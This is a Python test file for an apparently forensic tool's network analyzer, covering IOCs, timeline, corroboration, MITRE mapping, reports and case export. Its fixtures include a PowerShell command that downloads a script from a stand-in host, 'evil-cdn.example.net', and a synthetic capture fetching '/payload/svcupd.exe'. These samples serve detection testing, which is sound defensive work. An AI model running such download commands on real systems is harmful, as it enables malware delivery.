"""The Network Analyzer inside everything else: IOCs (DOMAIN, IP from
connections), Timeline (materialised DNS/HTTP/TLS, on-demand connections),
cross-source independence, Corroboration Search, MITRE / Risk, Pivot Search,
the Report and .cortexdf export / import."""

from __future__ import annotations

import ssl
from datetime import datetime, timezone
from pathlib import Path

import pytest

from app.core.analysis import AnalysisRun, AnalyzerType
from app.core.attack_chain import category_for_source_table
from app.core.findings import Finding, FindingCategory, FindingSeverity
from app.core.mitre import BEACONING_NOTE
from app.core.models import AcquisitionInput, LogEvent, RamNetworkConnection
from app.core.timeline import TimelineEventType
from app.db.connection import Database
from app.db.migrations import migrate
from app.db.repositories import TimelineFilters
from tests._synth_pcap import (
    T0, Rec, beacon_records, dns_query, dns_response, eth_udp, http_get,
    http_response, port_scan_records, tcp_session, write_pcap,
)

NET = Path(__file__).parent / "fixtures" / "network"
LOG_TAG = "CortexDF/LogAnalyzer"


def _import(m, cid, src, etype="Network"):
    return m.import_evidence(cid, src, etype, AcquisitionInput(),
                             on_duplicate=lambda _i: True)


def _analysed(m, cid, *names):
    evs = []
    for n in names:
        ev = _import(m, cid, n if isinstance(n, Path) else NET / n)
        m.run_network_analysis(ev.evidence_id)
        evs.append(ev)
    return evs


@pytest.fixture()
def case(manager):
    return manager.create_case("Network integration", "", "Investigator").case_id


# -- IOCs + Timeline -----------------------------------------------------------------
def test_domains_ips_and_timeline_from_real_captures(manager, case):
    [ev_dns, ev_http] = _analysed(manager, case, "dns.cap", "http.cap")
    s = manager.build_correlation(case)
    domains = {i.value for i in manager.list_iocs(case, ioc_type="DOMAIN")}
    assert {"www.netbsd.org", "google.com", "www.ethereal.com",
            "pagead2.googlesyndication.com", "www.example.notginh"} <= domains
    assert not any(d.endswith(".in-addr.arpa") for d in domains)   # PTR names are IPs
    assert not any(d.startswith("www.netbsd.org.") for d in domains)
    ips = {i.value for i in manager.list_iocs(case, ioc_type="IP_ADDRESS")}
    assert "65.208.228.223" in ips                                # http.cap web server
    # timeline: DNS / HTTP events materialised, connection starts not
    tl = lambda t: manager.timeline_count(case, filters=TimelineFilters(event_type=t))  # noqa: E731
    assert tl(TimelineEventType.DNS_QUERY) == 19 + 1
    assert tl(TimelineEventType.HTTP_REQUEST) == 2
    assert manager.timeline_count(
        case, filters=TimelineFilters(source_table="Net_Connections")) == 0
    conns = manager.network_counts(ev_dns.evidence_id)["connections"] + \
        manager.network_counts(ev_http.evidence_id)["connections"]
    assert manager.net_connection_timeline_count(case) == conns
    page = manager.net_connection_timeline_page(case, limit=5)
    assert page[0].event_type == "NETWORK_CONNECTION" and page[0].source_table == "Net_Connections"
    assert s.per_source.get("Net_Dns_Queries") == 20
    tl_find = next(f for f in manager.correlation_findings(case) if f.category == "TIMELINE")
    assert "Packet-capture DNS queries" in tl_find.summary


def test_a_domain_in_dns_and_tls_of_one_capture_is_not_cross_source(manager, case, tmp_path):
    ctx = ssl.create_default_context()
    inc, out = ssl.MemoryBIO(), ssl.MemoryBIO()
    sock = ctx.wrap_bio(inc, out, server_hostname="cdn.example.org")
    try:
        sock.do_handshake()
    except ssl.SSLWantReadError:
        pass
    recs = [Rec(T0, eth_udp("10.0.0.5", "10.0.0.1", 5353 + 1, 53, dns_query(7, "cdn.example.org"))),
            Rec(T0 + 0.01, eth_udp("10.0.0.1", "10.0.0.5", 53, 5354,
                                   dns_response(7, "cdn.example.org", ["203.0.113.80"])))]
    recs += tcp_session("10.0.0.5", "203.0.113.80", 50001, 443, T0 + 0.1, request=out.read())
    _analysed(manager, case, write_pcap(tmp_path / "d.pcap", recs))
    manager.build_correlation(case)
    ioc = manager.ioc_by_value(case, "DOMAIN", "cdn.example.org")
    assert ioc is not None and ioc.source_count == 2
    tables = {t for t, _r in manager._iocs.sources_for(ioc.ioc_id)}
    assert tables == {"Net_Dns_Queries", "Net_Tls_Handshakes"}
    # one capture, two protocols: one observation, not corroboration
    assert not any("corroborated across sources" in f.title
                   for f in manager.correlation_findings(case))
    assert manager.ioc_multi_source_count(case) == 0


def test_an_ip_in_a_capture_and_in_ram_is_cross_source(manager, case, tmp_path):
    p = write_pcap(tmp_path / "b.pcap", beacon_records(count=3))
    _analysed(manager, case, p)
    ram = manager.data_root.parent / "ram.bin"
    ram.write_bytes(b"R" * 64)
    ev = _import(manager, case, ram, "RAM")
    run = manager._runs.start(AnalysisRun(case_id=case, evidence_id=ev.evidence_id,
                                          analyzer_type=AnalyzerType.RAM, tool_name="t",
                                          started_at="2026-01-01T00:00:00.000000Z"))
    with manager.db.transaction():
        manager._ram.add_network([RamNetworkConnection(
            evidence_id=ev.evidence_id, run_id=run.run_id, source_plugin="windows.netstat",
            protocol="TCPv4", local_addr="10.0.0.99", local_port=50000,
            remote_addr="203.0.113.9", remote_port=443, state="ESTABLISHED")])
    manager.build_correlation(case)
    corr = [f for f in manager.correlation_findings(case) if f.category == "IOC"
            and f.severity == FindingSeverity.WARNING]
    assert [f.details["value"] for f in corr] == ["203.0.113.9"]
    assert set(corr[0].details["source_tables"]) == {"Net_Connections", "RAM_Network_Connections"}
    assert "appears in 2 independent source types" in corr[0].summary
    assert manager.ioc_multi_source_count(case) == 1


def test_network_ip_links_are_capped_but_the_count_is_true(manager, case, tmp_path):
    p = write_pcap(tmp_path / "scan.pcap", port_scan_records(ports=range(1, 251)))
    _analysed(manager, case, p)
    manager.build_correlation(case)
    ioc = manager.ioc_by_value(case, "IP_ADDRESS", "10.0.0.20")
    assert ioc.source_count == 250
    assert len(manager._iocs.sources_for(ioc.ioc_id)) == 200


# -- MITRE / Risk ----------------------------------------------------------------------
def test_port_scan_maps_to_t1046_and_scores_beaconing_does_not_map(manager, case, tmp_path):
    recs = beacon_records(count=22, jitter=[0.2 * ((i % 5) - 2) for i in range(22)])
    recs += port_scan_records(start=T0 + 100)
    recs.sort(key=lambda r: r.ts)
    _analysed(manager, case, write_pcap(tmp_path / "p.pcap", recs))
    manager.build_correlation(case)
    manager.compute_risk(case)
    maps = manager.mitre_mappings(case)
    assert [m.technique_id for m in maps] == ["T1046"]
    assert maps[0].technique_name == "Network Service Discovery" and maps[0].tactic == "Discovery"
    keys = {c.component_key: c for c in manager.risk_components(case)}
    assert keys["NETWORK_PORT_SCAN"].points == 10
    assert keys["NETWORK_BEACONING"].points == 8
    assert keys["MITRE_TECHNIQUE"].points == 3
    assert "not a verdict" in keys["NETWORK_BEACONING"].reason
    chain = manager.attack_chain(case)
    [node] = chain.nodes
    assert node.technique_id == "T1046" and node.categories == ["NETWORK"]
    notes = {n.component_key for n in chain.notes}
    assert "NETWORK_BEACONING" in notes             # scored, not a chain step
    html = Path(manager.generate_report(case).file_path).read_text(encoding="utf-8")
    assert BEACONING_NOTE.split(".")[0] in html


def test_attack_chain_category_for_network_tables():
    assert category_for_source_table("Net_Connections") == "NETWORK"
    assert category_for_source_table("Net_Dns_Queries") == "NETWORK"
    assert category_for_source_table("Log_Events") == "LOG"


# -- Corroboration Search -------------------------------------------------------------
_T = datetime(2026, 5, 1, 12, 0, tzinfo=timezone.utc)
_TS = "2026-05-01T12:00:00.000000Z"


def _logs_case(manager, cid, details, rule, eid):
    p = manager.data_root.parent / f"logs_{rule}.bin"
    p.write_bytes(rule.encode() * 20)
    ev = _import(manager, cid, p, "Logs")
    run = manager._runs.start(AnalysisRun(case_id=cid, evidence_id=ev.evidence_id,
                                          analyzer_type=AnalyzerType.LOG, tool_name="t",
                                          started_at="2026-01-01T00:00:00.000000Z"))
    with manager.db.transaction():
        [log_id] = manager._logs.add_events([LogEvent(
            evidence_id=ev.evidence_id, run_id=run.run_id, source="SYSMON",
            channel_or_log="x", windows_event_id=eid, summary="e", timestamp=_TS,
            details=details)])
    f = manager._findings.add(Finding(
        case_id=cid, category=FindingCategory.LOG, severity=FindingSeverity.INFO,
        title=f"{rule}: 1 matching event(s)", details={"rule": rule, "match_count": 1},
        source_reference=LOG_TAG))
    manager._finding_sources.add_many(f.finding_id, "Log_Events", [log_id])


def _capture_at(tmp_path, offset_s: float, name="c.pcap"):
    t = _T.timestamp() + offset_s
    recs = [Rec(t, eth_udp("10.0.0.5", "10.0.0.1", 5000, 53, dns_query(9, "evil-cdn.example.net"))),
            Rec(t + 0.01, eth_udp("10.0.0.1", "10.0.0.5", 53, 5000,
                                  dns_response(9, "evil-cdn.example.net", ["203.0.113.50"])))]
    recs += tcp_session(
        "10.0.0.5", "203.0.113.50", 50100, 80, t + 1,
        request=http_get("/payload/svcupd.exe", "evil-cdn.example.net",
                         ua="Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) "
                            "WindowsPowerShell/5.1.19041.1"),
        response=http_response(b"MZ" + b"\x00" * 500))
    # a second request, to a host the command does NOT name, that only
    # PowerShell's own User-Agent ties to the execution step
    recs += tcp_session(
        "10.0.0.5", "198.51.100.77", 50101, 80, t + 5,
        request=http_get("/status", "telemetry.example.org",
                         ua="Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) "
                            "WindowsPowerShell/5.1.19041.1"),
        response=http_response(b"ok"))
    return write_pcap(tmp_path / name, recs)


def test_corroboration_finds_the_network_side_of_execution_and_persistence(manager, case, tmp_path):
    _logs_case(manager, case, {"Image": r"C:\Windows\System32\powershell.exe",
                               "CommandLine": "powershell -c iwr http://evil-cdn.example.net/a.ps1"},
               "powershell_execution", 1)
    _logs_case(manager, case, {"ImagePath": r"C:\ProgramData\svcupd.exe", "ServiceName": "upd"},
               "service_created", 7045)
    _analysed(manager, case, _capture_at(tmp_path, 120))          # two minutes later
    manager.compute_risk(case)
    chain = manager.attack_chain(case)
    by = {n.technique_id: n for n in chain.nodes}
    ps = by["T1059.001"]
    fields = {(m.source_table, m.matched_field) for m in ps.corroborating_evidence}
    assert ("Net_Dns_Queries", "DNS query name") in fields
    assert ("Net_Http_Requests", "HTTP Host") in fields
    assert ("Net_Http_Requests", "HTTP User-Agent") in fields
    assert "NETWORK" in ps.corroborating_categories and ps.corroboration == 2
    svc = by["T1543.003"]
    sfields = {(m.source_table, m.matched_field) for m in svc.corroborating_evidence}
    assert ("Net_Http_Requests", "HTTP request file name") in sfields
    assert ("Net_Files", "reconstructed HTTP object name") in sfields


def test_corroboration_is_time_bounded_for_network_rows(manager, case, tmp_path):
    _logs_case(manager, case, {"Image": r"C:\Windows\System32\powershell.exe",
                               "CommandLine": "powershell -c iwr http://evil-cdn.example.net/a.ps1"},
               "powershell_execution", 1)
    _analysed(manager, case, _capture_at(tmp_path, 3 * 3600))     # three hours later
    manager.compute_risk(case)
    [node] = manager.attack_chain(case).nodes
    assert node.corroborating_evidence == [] and node.corroboration == 1


# -- Pivot Search ----------------------------------------------------------------------
def test_pivot_search_reaches_the_network_tables(manager, case):
    _analysed(manager, case, "dns.cap", "http.cap")
    manager.build_correlation(case)
    r = manager.pivot_search(case, "www.netbsd.org")
    net = r.group("Network")
    assert net is not None and {m.source_table for m in net.matches} == {"Net_Dns_Queries"}
    assert r.group("IOCs") is not None
    # an address found only inside a DNS answer list -- matched exactly
    r = manager.pivot_search(case, "204.152.190.12")
    assert any(m.source_table == "Net_Dns_Queries" and m.matched_field.startswith("resolved")
               for m in r.group("Network").matches)
    assert manager.pivot_search(case, "204.152.190.1").group("Network") is None


# -- Report ------------------------------------------------------------------------------
def test_report_has_a_network_section_only_when_the_case_has_a_capture(manager, case):
    other = manager.create_case("no capture", "", "Investigator").case_id
    html_other = Path(manager.generate_report(other).file_path).read_text(encoding="utf-8")
    assert "Network Analysis (Packet Captures)" not in html_other
    assert "5. Indicators of Compromise" in html_other                # numbering unchanged
    _analysed(manager, case, "http.cap")
    manager.build_correlation(case)
    html = Path(manager.generate_report(case).file_path).read_text(encoding="utf-8")
    assert "5. Network Analysis (Packet Captures)" in html
    assert "6. Indicators of Compromise" in html
    assert "download.html" in html and "www.ethereal.com" in html
    assert "Nothing was decrypted" in html


# -- export / import ------------------------------------------------------------------------
def test_export_import_keeps_network_rows_and_reconstructed_files(manager, case, tmp_path):
    [ev] = _analysed(manager, case, "http.cap")
    manager.build_correlation(case)
    keys = tmp_path / "keys"
    keys.mkdir()
    bundle = tmp_path / "net.cortexdf"
    manager.export_case(case, bundle, "pw pw pw pw", key_dir=keys)
    root = tmp_path / "dest"
    root.mkdir()
    db = Database(root / "cortexdf.db")
    migrate(db)
    from app.core.case_manager import CaseManager
    dest = CaseManager(db, root, actor="dest")
    try:
        dest.import_case(bundle, "pw pw pw pw")
        [dev] = dest.list_evidence(case)
        assert dev.evidence_type == "Network"
        assert dest.network_counts(dev.evidence_id) == manager.network_counts(ev.evidence_id)
        files = [f for f in dest.net_files_page(dev.evidence_id) if f.status == "RECONSTRUCTED"]
        assert len(files) == 2
        for f in files:
            p = Path(f.stored_path)
            assert p.is_file() and str(root) in str(p)       # the local copy, not the origin's
        assert dest.timeline_count(case, filters=TimelineFilters(
            event_type=TimelineEventType.HTTP_REQUEST)) == 2
    finally:
        db.close()


def test_a_build_with_no_materialised_events_still_counts_as_built(manager, case):
    """A scan-only capture: the build writes IOCs but no timeline row (connection
    starts are on demand). It must still read as built -- not "never run"."""
    _analysed(manager, case, "nmap_standard_scan.pcap")
    s = manager.build_correlation(case)
    assert s.timeline_event_count == 0 and s.ioc_count == 2
    built = manager.correlation_built_at(case)
    assert built == s.built_at
    html = Path(manager.generate_report(case).file_path).read_text(encoding="utf-8")
    assert "The timeline has been built but holds no stored events" in html
    assert "The timeline has not been built yet" not in html
